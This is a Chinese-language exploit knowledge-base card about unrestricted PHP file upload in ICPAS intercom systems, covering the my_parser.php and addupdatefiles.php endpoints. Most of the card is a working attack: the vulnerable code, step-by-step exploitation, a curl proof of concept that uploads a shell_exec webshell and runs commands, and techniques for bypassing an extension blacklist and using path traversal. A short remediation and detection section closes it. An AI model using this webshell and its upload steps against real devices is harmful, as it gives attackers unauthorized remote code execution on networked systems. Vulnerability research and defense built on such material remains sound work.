---
id: web-generic-file-upload-icpas-my-parser-addupdatefiles-php-webshell
title: ICPAS upload/my_parser.php 与 php/addupdatefiles.php 原始文件名直传：不校验扩展名写入 files/upload 目录 getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: icpas-my-parser-addupdatefiles-unrestricted-upload
tags:
- php
- file-upload
- webshell
- rce
- icpas
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:17:21+08:00'
  notes: 已对照原文代码与图01核对：my_parser.php 的 ./files/ + 原始文件名 move_uploaded_file 与上传请求图一致，addupdatefiles.php 代码一致且返回码反置属实；已修正卡内未经验证的 addupdatefiles 落点=Web根/upload 断言（dirname^4 落点取决于部署，原文无该接口截图）；与既有 addscenedata/uploadjson/addmediadata 卡对比端点、参数、落点均不同，非同链，并列保留；未设置版本，原文无版本标记
url: /docs/web/generic/file-upload/web-generic-file-upload-icpas-my-parser-addupdatefiles-php-webshell/
draft: false
kb_aliases:
- ICPAS my_parser.php 任意上传
- ICPAS addupdatefiles.php 任意上传
- IP 网络对讲广播系统 upload/files webshell
- 原始文件名直传 move_uploaded_file
- 多个弱上传点批量挖掘
---

## 一句话结论

ICPAS 的 `upload/my_parser.php` 和 `php/addupdatefiles.php` 都直接把 `$_FILES['upload']['name']` 拼进固定上传目录后调用 `move_uploaded_file`，既不校验扩展名/MIME 也不重命名：前者落到脚本目录下的 `files/`（即 Web 根下的 `/upload/files/`），后者落到四层 `dirname` 计算出的 `/upload/`（实际位置取决于部署层级，原文未验证该接口），攻击者上传 `11.php` 这类 PHP 文件即可通过对应 URL 访问执行，获得 webshell。

## 原理

- `upload/my_parser.php` 关键代码：

```php
$tmpFilePath = $_FILES['upload']['tmp_name'];
if ($tmpFilePath != ""){
    $newFilePath = "./files/" . $_FILES['upload']['name'];
    if(!move_uploaded_file($tmpFilePath, $newFilePath)) { $error = true; }
}
```

- `php/addupdatefiles.php` 关键代码：

```php
$newFilePath = dirname(dirname(dirname(dirname(__FILE__))))."/upload/" . $_FILES['upload']['name'];
if(!move_uploaded_file($tmpFilePath, $newFilePath)) {
    echo '{"res": "1"}';
} else {
    echo '{"res": "0"}';
}
```

- 两个接口的文件名都完全来自客户端 multipart 表单，没有 `pathinfo`/`in_array` 扩展名白名单、没有真实 MIME 或文件头校验、没有 `uniqid` 重命名，也没有禁止文件名中的路径分隔符。
- 落点目录都在 Web 根下且由同一个 nginx + PHP 进程解析：`my_parser.php` 的 `./files/` 相对脚本目录即 `/upload/files/`，原文上传后给出的访问地址就是 `/upload/files/11.php`；`addupdatefiles.php` 的落点为 `dirname(dirname(dirname(dirname(__FILE__))))."/upload/"`，即脚本所在 `php/` 目录之上三级的 `upload/`；是否恰好位于 Web 根取决于部署层级，原文未给出该接口的上传验证截图，落点需按目标实测。
- 为什么成立：Web 服务器对所有 `.php` 请求交给 PHP 解析，而上传目录没有做“禁止脚本执行”配置，因此上传成功的 PHP 文件被直接当作代码执行。
- 细节：两处代码在 Windows 下会先对 `tmp_name`/`newFilePath` 做 `mb_convert_encoding(..., "GBK", "UTF-8")`，说明目标为 Windows 设备；`addupdatefiles.php` 的返回码是反的（移动成功回 `{"res":"0"}`，失败回 `{"res":"1"}`），判断成败时不能只看 res 值。
- 原文对 `my_parser.php` 给出了完整的上传请求/响应截图（`filename="11.php"`、内容 `<?php phpinfo();?>`、HTTP 200），`addupdatefiles.php` 只给出代码与 URL，故整体置信度标 medium。

## 触发条件

- 目标为 ICPAS/IP 网络对讲广播系统，`/upload/my_parser.php` 或 `/php/addupdatefiles.php` 可达（原文未说明鉴权要求，此类接口常无鉴权）。
- 上传目录存在且 PHP 进程可写；Web 服务器对上传目录下的 `.php` 文件启用解析（默认 PHP 站点通常如此）。
- 攻击者可发送 multipart POST，字段名均为 `upload`。

## 利用步骤

1. 准备最小 webshell，如 `<?php echo shell_exec($_GET['cmd']); ?>`，文件名 `11.php`。
2. 上传到 `/upload/my_parser.php`，字段名 `upload`；响应为空或 200 通常表示 `move_uploaded_file` 成功。
3. 访问 `http://target/upload/files/11.php?cmd=whoami` 验证执行（对应原文给出的 `/upload/files/11.php`）。
4. 若 `upload/files/` 不可写或目录不存在，改试 `php/addupdatefiles.php`，同样以 `upload` 字段上传；注意其响应 `{"res":"0"}` 才代表移动成功。
5. 如果文件名中的路径分隔符被系统处理成目录，可用 `../` 调整落点，把文件写到其它 Web 可执行目录。

## PoC

```bash
cat > 11.php <<'EOF'
<?php echo shell_exec($_GET['cmd']); ?>
EOF

# 上传点一：落点 /upload/files/
curl -s -F "upload=@11.php;filename=11.php" "http://target/upload/my_parser.php"
curl -s "http://target/upload/files/11.php?cmd=whoami"

# 上传点二：落点 <dirname^4>/upload/（原文未验证，需先确认目录映射）
curl -s -F "upload=@11.php;filename=11.php" "http://target/php/addupdatefiles.php"
curl -s "http://target/upload/11.php?cmd=whoami"
```

## 变体与关联

- **同设备其它上传点**：`php/addscenedata.php` 落 `../images/scene/`，`php/addmediadata.php`/`addmediadatapath.php` 的 `fullpath`/`subpath` 可控目录，见 [[web-generic-file-upload-icpas-addscenedata-php-webshell]]、[[web-generic-file-upload-icpas-addmediadata-fullpath-upload-arbitrary-write]]。
- **同设备任意写替代**：若上传目录不可执行，可用 `php/uploadjson.php` 的路径穿越写任意 Web 目录，见 [[web-generic-file-upload-icpas-uploadjson-path-traversal-arbitrary-write]]。
- **批量审计思路**：这类设备 PHP 前端大量使用 `move_uploaded_file` + 原始文件名，审计时 grep `move_uploaded_file`、`$_FILES` 可一次性找出一批弱上传点，逐个验证落点是否在 Web 根内。
- **扩展名黑名单场景**：若后续版本加了黑名单，可尝试 `.php5`/`.phtml`/`.phar`、大小写、双写、`;` 截断或 `.htaccess`/`.user.ini`（取决于中间件）。

## 检测与防御

- **修复**：上传目录移出 Web 根；扩展名白名单并校验真实 MIME/文件头；服务端随机重命名；`basename()` 去除路径；上传目录禁用脚本解析（`php_flag engine off` 或 Nginx `location` 不转发 PHP）。
- **加固**：Web 进程最小权限；对 `/upload/`、`/upload/files/` 设置只读静态资源策略；统一鉴权所有 PHP 接口，不能只靠前端菜单。
- **检测**：监控 `/upload/my_parser.php`、`/php/addupdatefiles.php` 的 multipart 请求与上传后紧跟的 `.php` 访问；审计 Web 目录新增可执行文件。
